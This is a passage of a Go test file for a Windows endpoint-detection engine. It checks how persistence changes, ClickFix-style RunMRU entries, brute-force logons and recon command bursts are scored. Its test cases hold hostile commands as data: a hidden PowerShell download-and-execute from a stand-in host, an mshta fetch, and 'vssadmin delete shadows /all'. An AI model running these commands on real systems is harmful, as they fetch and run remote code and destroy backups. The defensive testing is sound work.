		{"task evil", "TASK", Change{Name: `Updater`, Detail: `powershell.exe -w hidden -c "iex (irm https://a.example/a)"`, Created: true}, 3, 4},
		{"task evil in ms tree", "TASK", Change{Name: `Microsoft\Windows\Foo\Bar`, Detail: `cmd /c C:\Users\Public\a.bat`, Created: true}, 2, 4},
		{"startup lnk", "STARTUP-DIR", Change{Scope: `C:\Users\bob\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup`, Name: "upd.lnk", Detail: `C:\Windows\System32\cmd.exe /c powershell -w hidden -file C:\Users\Public\a.ps1`, Created: true}, 3, 4},
		{"startup plain", "STARTUP-DIR", Change{Scope: `C:\Users\bob\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup`, Name: "Spotify.lnk", Detail: `C:\Users\bob\AppData\Roaming\Spotify\Spotify.exe`, Created: true}, 1, 2},
		{"boot autochk", "BOOT-EXEC", Change{Name: "BootExecute", New: `autocheck autochk /r \??\C:; autocheck autochk *`}, -1, 0},
		{"boot evil", "BOOT-EXEC", Change{Name: "BootExecute", New: `autocheck autochk *; evil`}, 3, 3},
		{"clickfix via watch", "RUNMRU", Change{Name: "a", New: `mshta https://x.example/v # captcha verification\1`, Created: true}, 4, 4},
		{"runmru benign", "RUNMRU", Change{Name: "b", New: `notepad\1`, Created: true}, -1, 0},
	}
	for _, c := range cases {
		e := NewEngine()
		ch := c.c
		ch.Watch = WatchByID(c.watch)
		if ch.Watch == nil {
			t.Fatalf("no watch %s", c.watch)
		}
		a := e.EvaluateChange(&ch)
		lvl := 0
		if a != nil {
			lvl = a.Level
		}
		if c.min == -1 {
			if lvl > 0 {
				t.Errorf("%s: FALSE POSITIVE level %d score %d", c.name, lvl, a.Score)
			}
			continue
		}
		if lvl < c.min || lvl > c.max {
			s := -1
			if a != nil {
				s = a.Score
			}
			t.Errorf("%s: level %d (score %d), wanted %d..%d", c.name, lvl, s, c.min, c.max)
		}
	}
}

func TestThresholdAndCooldown(t *testing.T) {
	e := NewEngine()
	now := time.Now()
	e.Now = func() time.Time { return now }
	fail := func() *Alert {
		return e.Evaluate(&Event{Kind: KindWinEvent, Channel: "security", ID: 4625, Fields: map[string]string{"targetusername": "bob", "ipaddress": "1.2.3.4"}})
	}
	for i := 0; i < 9; i++ {
		if fail() != nil {
			t.Fatal("fired too early")
		}
		now = now.Add(time.Second)
	}
	if fail() == nil {
		t.Fatal("brute force not detected at 10 failures")
	}
	// cooldown
	a := e.Evaluate(proc(`C:\Windows\System32\vssadmin.exe`, "vssadmin delete shadows /all"))
	b := e.Evaluate(proc(`C:\Windows\System32\vssadmin.exe`, "vssadmin delete shadows /all"))
	if a == nil || b != nil {
		t.Fatal("cooldown broken")
	}
	// recon burst
	e = NewEngine()
	var last *Alert
	for _, tool := range []string{"whoami", "ipconfig", "systeminfo", "net", "tasklist"} {
		if x := e.Evaluate(proc(`C:\Windows\System32\`+tool+".exe", tool)); x != nil {
			last = x
		}
	}
	if last == nil || last.RuleID != "RECON" {
		t.Fatal("recon burst not detected")
	}
}

func TestRuleIDsUnique(t *testing.T) {
	seen := map[string]bool{}
	for _, r := range All {
		if seen[r.ID] {
			t.Errorf("duplicate rule id %s", r.ID)
		}
		seen[r.ID] = true
		if r.Title == "" || r.Explain == "" || r.Advice == "" {
			t.Errorf("rule %s lacks text", r.ID)
		}
		if strings.Contains(r.Explain, "T1") && strings.Contains(r.Explain, "MITRE") {
			t.Errorf("rule %s: jargon in explanation", r.ID)
		}
	}
	for _, w := range Watches {
		if w.Kind == "" && (w.Title == "" || w.Explain == "" || w.Advice == "") {
			t.Errorf("watch %s lacks text", w.ID)
		}
	}
}
